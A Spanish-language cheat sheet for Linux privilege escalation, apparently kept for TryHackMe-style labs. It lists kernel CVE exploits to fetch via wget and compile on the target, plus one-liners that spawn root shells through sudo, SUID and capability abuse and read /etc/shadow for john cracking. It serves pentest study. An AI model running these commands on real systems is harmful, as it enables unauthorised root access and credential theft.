# PrivEsc Linux Kernel

Escalada de privilegios explotando el kernel. Flujo completo cuando `uname -a` revela un kernel antiguo.

## 1. Identificar kernel y distro

```bash
uname -a                    # kernel exacto: 3.13.0-24-generic #46-Ubuntu SMP ...
cat /etc/os-release         # distro y versión
cat /etc/issue
gcc --version               # ¿hay gcc para compilar el exploit?
cat /proc/sys/kernel/unprivileged_userns_clone   # no existe = userns habilitados
```

Fingerprint sin acceso (SSH banner → distro):
```bash
nmap -sV <IP>               # OpenSSH 6.6.1p1 Ubuntu → Ubuntu 14.04
sudo nmap -O --osscan-guess <IP>   # rango de kernel (ej. Linux 3.8-3.16)
```

## 2. Buscar exploit compatible

```bash
searchsploit linux kernel <versión> <distro>     # ej. searchsploit linux kernel 3.13 ubuntu
searchsploit -x <EDB-ID> --disable-colour         # LEER el código antes de correrlo
```

CVEs clásicos por kernel:

| Kernel / SO | CVE | Exploit |
| --- | --- | --- |
| Ubuntu 12.04–15.04, kernel 3.13–3.19 | CVE-2015-1328 (overlayfs) | EDB-37292 (`ofs.c`) |
| 2.6.22 – 4.8.3 | CVE-2016-5195 (Dirty COW) | EDB-40611 / 40847 |
| 3.8.1 – 4.4.1 | CVE-2016-0728 (keyring UAF) | EDB-40113 |
| 2.6.15 – 4.9.11 | CVE-2017-6074 (DCCP double-free) | EDB-41995 |
| 4.6 – 4.8.3 | CVE-2017-7308 (packet socket) | EDB-42463 |

## 3. Revisar ANTES de ejecutar (obligatorio)

- **Requisitos**: gcc en el objetivo, user namespaces, arquitectura (x86_64).
- **Mecanismo**: qué toca (¿`/etc/ld.so.preload`? ¿memoria? ¿solo lee?).
- **Efectos secundarios**: archivos creados, si se autolimpia, riesgo de panic.
- **Instrucciones del autor**: comando de compilación y de ejecución.

## 4. Transferir (servidor HTTP + wget)

```bash
# Kali:
mkdir -p /tmp/www && cp <exploit.c> /tmp/www/
cd /tmp/www && python3 -m http.server 8888    # puerto libre (8000 suele estar ocupado)

# Objetivo:
wget http://<IP-Kali>:8888/<exploit.c>
```

IP de Kali por la VPN THM: `ip addr show tun1` (ej. `192.168.131.171`).

## 5. Compilar en el objetivo y ejecutar

```bash
gcc <exploit.c> -o exploit -w    # compilar AHÍ: evita mismatch de glibc
./exploit
id                               # confirmar uid=0(root)
```

## 6. Verificar y limpiar

```bash
cat /root/root.txt /root/flag.txt 2>/dev/null
find / -name 'flag*' -type f 2>/dev/null | grep -vE '/proc|/sys'
# Comprobar que el exploit no dejó basura:
ls -la /etc/ld.so.preload /tmp/ofs-lib.* /tmp/ns_sploit 2>/dev/null
# Apagar el servidor HTTP en Kali:
pkill -f "http.server 8888"
```

## 7. Abuso de sudo (cuando `sudo -l` da binarios)

```bash
sudo -l                          # qué binarios corren con sudo (NOPASSWD)
```

Buscar cada binario en GTFOBins (`https://gtfobins.github.io/#suid` para SUID). Patrones comunes:

```bash
# find: leer archivos como root con -exec (hereda el privilegio)
sudo find / -name flag2.txt -exec cat {} \;
sudo find /etc -maxdepth 1 -name shadow -exec grep "^usuario" {} \;

# find: shell root directa
sudo find . -exec /bin/sh -p \;

# less / nano: leer cualquier archivo y salir con q (less) o Ctrl+X (nano)
sudo less /etc/shadow

# nmap antiguo (≤6.x): modo interactivo → !shell
sudo nmap --interactive
> !sh

# apache2: filtrar 1ª línea de un archivo en el error
sudo apache2 -f /etc/shadow
```

LD_PRELOAD (`env_keep+=LD_PRELOAD`): ver `Sudo y su.md` sección 5c.

## 8. SUID (bit de ejecución del owner)

```bash
find / -type f -perm -04000 -ls 2>/dev/null   # listar SUID/SGID
```

- Comparar con GTFOBins filtrando `suid`: `https://gtfobins.github.io/#+suid`
- `base64` en SUID → lee cualquier archivo como root:
  ```bash
  base64 /home/ubuntu/flag3.txt | base64 -d
  base64 /etc/shadow # hashes para john
  ```
- `nano` en SUID → leer/editar cualquier archivo (`nano /etc/shadow`).
- Contraseñas en shadow → `unshadow passwd.txt shadow.txt > passwords.txt` → `john --wordlist=rockyou.txt passwords.txt`.
- Reutilización: probar la misma contraseña con `echo pass | su - usuario -c "id"`.

## 9. Linux capabilities (`getcap`)

```bash
getcap -r / 2>/dev/null     # binarios con capacidades (NO se ven con find -perm SUID)
```

- `cap_setuid+ep` en un editor (`vim`, `view`) → shell root (GTFOBins `vim`):
  ```bash
  vim -c ':py import os; os.setuid(0); os.system("/bin/sh")'
  # requiere vim con +python; si da "E319" → sin python compilado
  ```
- `cap_net_raw` (ping, traceroute, mtr) → solo sockets crudos, **no da root**.
- Un flag `-rw-r--r--` se lee directo: `cat flag.txt` — probar siempre `cat` antes de explotar.

## Solución de problemas

- **La máquina no responde** → comprobar VPN (`sudo openvpn --config <cfg>.ovpn`) y ruta: `ip route get <IP>`; si falta: `sudo ip route add 10.64.0.0/12 via 192.168.128.1 dev tun0 metric 200`. Dos OpenVPN con el mismo config se borran la ruta al cerrarse.
- **gcc: "No such file"** → el archivo se transfirió con otro nombre; `ls` para confirmar.
- **"can't access tty"** al ejecutar → normal en SSH no interactivo; el exploit sigue funcionando.
- **SSH "Permission denied"** sin prompt de contraseña → usar `expect` para enviar la password.
